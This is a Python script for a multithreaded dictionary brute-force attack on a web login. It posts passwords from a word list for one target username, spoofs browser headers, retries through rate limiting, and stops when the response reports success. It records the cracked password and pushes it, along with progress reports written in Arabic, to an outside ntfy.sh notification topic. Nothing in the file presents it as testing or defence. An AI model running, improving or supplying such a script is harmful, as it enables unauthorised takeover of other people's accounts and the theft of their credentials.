import os, time, threading
import requests

API = os.environ["API"]; TOPIC = os.environ["TOPIC"]; USER = os.environ["USER"]
WORKERS = int(os.environ.get("WORKERS", "20"))
DELAY = float(os.environ.get("DELAY", "0.02"))
BUDGET = int(os.environ.get("BUDGET", "19000"))

words = [w for w in open("words.txt", encoding="utf-8").read().split("\n") if w]
total = len(words)
idx = 0
lock = threading.Lock()
stop = threading.Event()
consumed = 0
t0 = time.time()

def ntf(msg):
    try:
        requests.post("https://ntfy.sh/" + TOPIC, data=msg.encode(), timeout=10)
    except Exception:
        pass

def take():
    global idx
    with lock:
        if idx >= total:
            return None
        w = words[idx]; idx += 1
        return w

def worker():
    global consumed
    s = requests.Session()
    s.headers.update({"X-Requested-With": "XMLHttpRequest",
                      "Accept": "application/json",
                      "User-Agent": "Mozilla/5.0"})
    while not stop.is_set():
        w = take()
        if w is None:
            return
        for _ in range(6):
            try:
                r = s.post(API, data={"username-or-email": USER, "password": w}, timeout=15)
            except Exception:
                time.sleep(1); continue
            if r.status_code == 429:
                time.sleep(2); continue
            break
        else:
            continue
        with lock:
            consumed += 1
        with open("done.txt", "a", encoding="utf-8") as f:
            f.write(w + "\n")
        if '"success":true' in r.text.replace(" ", ""):
            open("found.flag", "w").write(w)
            ntf("FOUND: " + w)
            print("FOUND:", w, flush=True)
            stop.set()
            return
        time.sleep(DELAY)

def reporter():
    nxt = 3600
    while not stop.is_set():
        time.sleep(20)
        el = time.time() - t0
        if el >= BUDGET:
            stop.set(); return
        if el >= nxt:
            rate = consumed / max(el, 1)
            ntf("تقدم: %d/%d | %.1f/ث | %.0f دقيقة" % (consumed, total, rate, el / 60))
            nxt += 3600

ntf("بدأت دفعة: %d كلمة" % total)
ts = [threading.Thread(target=worker, daemon=True) for _ in range(WORKERS)]
for t in ts: t.start()
rp = threading.Thread(target=reporter, daemon=True); rp.start()
for t in ts: t.join()
stop.set()
open("advance.txt", "w").write(str(consumed))
print("انتهت الدفعة | تقدم:", consumed, "من", total)
ntf("انتهت دفعة: %d محاولة" % consumed)
